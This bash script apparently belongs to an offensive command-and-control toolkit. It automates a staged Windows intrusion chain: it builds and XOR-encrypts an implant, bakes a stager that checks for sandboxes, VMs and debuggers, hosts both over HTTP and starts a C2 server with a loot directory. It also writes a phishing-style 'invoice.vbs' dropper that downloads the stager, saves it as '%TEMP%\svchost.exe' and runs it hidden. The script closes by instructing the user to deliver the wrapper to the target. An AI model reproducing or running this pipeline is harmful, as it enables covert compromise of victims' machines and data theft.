#!/bin/bash
set -euo pipefail

# deliver-staged.sh — automate the staged multi-stage delivery flow.
#
# downloader → stager → implant → C2, built and hosted in one command.
#
#   build implant → stage-encrypt → bake stager → host stage-2 → start Jebat → emit wrapper
#
# Optional `--kasturi-laksamana` uploads the baked stager to Kasturi and generates a
# delivery wrapper pointing at its download URL (requires Kasturi running).

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BASE_DIR="$(cd "$SCRIPT_DIR/../.." && pwd)"

BADANG_DIR="$BASE_DIR/badang-pahlawan"
JEBAT_DIR="$BASE_DIR/jebat-panglima"

# ── Config (override via env) ─────────────────────────────────────────────
STAGE_KEY="${STAGE_KEY:-Testing123!}"                       # XOR stage key (raw string)
STAGE_URL="${STAGE_URL:-http://127.0.0.1:8000/implant.enc}" # where stage-2 is hosted
STAGE_CHECK="${STAGE_CHECK:-none}"                          # loader gate (none|all|sandbox|debug|vm)
HTTP_PORT="${HTTP_PORT:-8000}"                              # local stage-2 host port
HTTP_HOST="${HTTP_HOST:-127.0.0.1}"                         # local stage-2 bind
RC4_KEY="${RC4_KEY:-aabbccddee112233}"                      # hex RC4 key (implant ↔ Jebat)
SMB_PORT="${SMB_PORT:-4445}"                                # Jebat SMB listener port
DELIVER_FMT="${DELIVER_FMT:-vbs}"                           # Kasturi wrapper format
USE_KASTURI=0
KASTURI_SERVER="${KASTURI_SERVER:-http://127.0.0.1:8080}"
KASTURI_USER="${KASTURI_USER:-admin}"
KASTURI_PASS="${KASTURI_PASS:-admin}"

for arg in "$@"; do
    case "$arg" in
        --kasturi) USE_KASTURI=1 ;;
        *) echo "unknown arg: $arg"; exit 1 ;;
    esac
done

OUTDIR="$SCRIPT_DIR/../.staged-output"
rm -rf "$OUTDIR"
mkdir -p "$OUTDIR"

PASS=0; FAIL=0

step() { echo ""; echo "── $1 ──────────────────────────────────"; }
pass() { echo "  [+] $1"; PASS=$((PASS+1)); }
fail() { echo "  [!] $1"; FAIL=$((FAIL+1)); }

step "STEP 1: Build the implant (stage 2)"
if (cd "$BADANG_DIR" && cargo build --release --target x86_64-pc-windows-gnu --bin implant 2>/dev/null); then
    pass "implant.exe built"
else
    fail "implant.exe build failed"
    exit 1
fi
IMPLANT="$BADANG_DIR/target/x86_64-pc-windows-gnu/release/implant.exe"
cp "$IMPLANT" "$OUTDIR/implant.exe"

step "STEP 2: stage-encrypt the implant"
if (cd "$BADANG_DIR" && ./target/release/badang-cli stage-encrypt \
    --payload "$IMPLANT" --key "$STAGE_KEY" --output "$OUTDIR/implant.enc" -x -c 2>/dev/null); then
    pass "implant.enc produced ($(stat -c%s "$OUTDIR/implant.enc") bytes)"
else
    fail "stage-encrypt failed"
    exit 1
fi

step "STEP 3: Bake the stager config + build it"
if (cd "$BADANG_DIR" \
    && BADANG_BAKE_STAGE_URL="$STAGE_URL" \
       BADANG_BAKE_STAGE_KEY="$STAGE_KEY" \
       BADANG_BAKE_STAGE_CHECK="$STAGE_CHECK" \
       cargo build --release --target x86_64-pc-windows-gnu --bin badang-cli 2>/dev/null); then
    pass "stager baked + built"
else
    fail "stager build failed"
    exit 1
fi
STAGER="$BADANG_DIR/target/x86_64-pc-windows-gnu/release/badang-cli.exe"
cp "$STAGER" "$OUTDIR/stager.exe"

step "STEP 4: Host stage-2 (implant.enc) + stager"
STAGE_DIR="$OUTDIR/stage"
mkdir -p "$STAGE_DIR"
cp "$OUTDIR/implant.enc" "$STAGE_DIR/implant.enc"
cp "$OUTDIR/stager.exe" "$STAGE_DIR/stager.exe"
if command -v python3 >/dev/null 2>&1; then
    python3 -m http.server "$HTTP_PORT" --bind "$HTTP_HOST" --directory "$STAGE_DIR" \
        >/dev/null 2>&1 &
    HTTP_PID=$!
    sleep 1
    if kill -0 "$HTTP_PID" 2>/dev/null; then
        pass "stage-2 served at $STAGE_URL (PID $HTTP_PID)"
        # The delivery wrapper downloads the *stager* (stage 1), which then does
        # its own gated fetch of implant.enc from the baked STAGE_URL.
        STAGER_URL="http://$HTTP_HOST:$HTTP_PORT/stager.exe"
        pass "stager served at $STAGER_URL"
    else
        fail "HTTP server failed to start"
        exit 1
    fi
else
    fail "python3 not found — cannot host stage-2"
    exit 1
fi

step "STEP 5: Start Jebat (C2)"
JEBAT_RUNNING=0
if ss -tln 2>/dev/null | grep -q ":9090 "; then
    pass "Jebat already running on :9090"
    JEBAT_RUNNING=1
elif [ -f "$JEBAT_DIR/target/release/jebat" ]; then
    JEBAT_CONF="$OUTDIR/jebat.toml"
    cat > "$JEBAT_CONF" <<TOML
[server]
api_bind = "0.0.0.0:9090"
db_path = "$OUTDIR/jebat.db"
log_level = "warn"
loot_dir = "$OUTDIR/loot"

[[listeners]]
protocol = "smb"
bind = "0.0.0.0"
port = $SMB_PORT
rc4_key = "$RC4_KEY"
TOML
    "$JEBAT_DIR/target/release/jebat" serve --config "$JEBAT_CONF" >/dev/null 2>&1 &
    JEBAT_PID=$!
    sleep 2
    if kill -0 "$JEBAT_PID" 2>/dev/null; then
        pass "Jebat started (PID $JEBAT_PID, SMB :$SMB_PORT, API :9090)"
        JEBAT_RUNNING=1
    else
        fail "Jebat failed to start"
    fi
else
    fail "Jebat binary not found — build it first (cd jebat-panglima && cargo build --release)"
fi

step "STEP 6: Emit delivery wrapper"
if [ "$USE_KASTURI" -eq 1 ]; then
    # Upload the baked stager to Kasturi + generate a wrapper pointing at it.
    if command -v curl >/dev/null 2>&1; then
        TOKEN=$(curl -s -X POST "$KASTURI_SERVER/api/auth/login" \
            -H 'Content-Type: application/json' \
            -d "{\"username\":\"$KASTURI_USER\",\"password\":\"$KASTURI_PASS\"}" \
            | python3 -c 'import sys,json; print(json.load(sys.stdin).get("token",""))' 2>/dev/null || true)
        if [ -n "$TOKEN" ]; then
            UP=$(curl -s -X POST "$KASTURI_SERVER/api/payloads/upload-raw?filename=stager.exe" \
                -H "Authorization: Bearer $TOKEN" \
                -H 'Content-Type: application/octet-stream' \
                --data-binary "@$STAGER" 2>/dev/null)
            STAGER_ID=$(echo "$UP" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("id",""))' 2>/dev/null || true)
            if [ -n "$STAGER_ID" ]; then
                STAGER_URL="$KASTURI_SERVER/api/payloads/$STAGER_ID/download"
                WRAP=$(curl -s -X POST "$KASTURI_SERVER/api/payloads/generate" \
                    -H "Authorization: Bearer $TOKEN" \
                    -H 'Content-Type: application/json' \
                    -d "{\"type\":\"$DELIVER_FMT\",\"stager_url\":\"$STAGER_URL\"}" 2>/dev/null)
                WID=$(echo "$WRAP" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("id",""))' 2>/dev/null || true)
                if [ -n "$WID" ]; then
                    pass "Kasturi: stager uploaded (id=$STAGER_ID), $DELIVER_FMT wrapper generated (id=$WID)"
                    echo "        wrapper URL: $KASTURI_SERVER/api/payloads/$WID/download"
                else
                    fail "Kasturi wrapper generation failed: $WRAP"
                fi
            else
                fail "Kasturi stager upload failed: $UP"
            fi
        else
            fail "Kasturi login failed"
        fi
    else
        fail "curl not found — cannot drive Kasturi API"
    fi
else
    # Local wrapper: a bare VBS that downloads + runs the baked *stager* (stage 1).
    # The stager then does its own gated fetch of implant.enc from STAGE_URL.
    WRAPPER="$OUTDIR/invoice.vbs"
    cat > "$WRAPPER" <<VBS
Set objHTTP = CreateObject("MSXML2.ServerXMLHTTP.6.0")
objHTTP.Open "GET", "$STAGER_URL", False
objHTTP.Send
Set objStream = CreateObject("ADODB.Stream")
objStream.Type = 1
objStream.Open
objStream.Write objHTTP.responseBody
objStream.SaveToFile CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\svchost.exe", 2
objStream.Close
CreateObject("WScript.Shell").Run CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\svchost.exe", 0, False
VBS
    pass "delivery wrapper emitted: $WRAPPER"
    echo "        (downloads the stager → stager gates → fetches implant.enc → beacons)"
fi

step "SUMMARY"
echo "  stage key:    $STAGE_KEY"
echo "  stage URL:    $STAGE_URL"
echo "  RC4 key:      $RC4_KEY"
echo "  C2 (SMB):     :$SMB_PORT  |  API :9090"
echo "  artifacts:    $OUTDIR"
echo "  passed: $PASS, failed: $FAIL"
echo ""
echo "  Next: deliver the wrapper to the target, then check Jebat for a checkin:"
echo "    sqlite3 $OUTDIR/jebat.db 'SELECT hex(agent_id), hostname, last_checkin FROM implants;'"

if [ "$FAIL" -gt 0 ]; then
    exit 1
fi
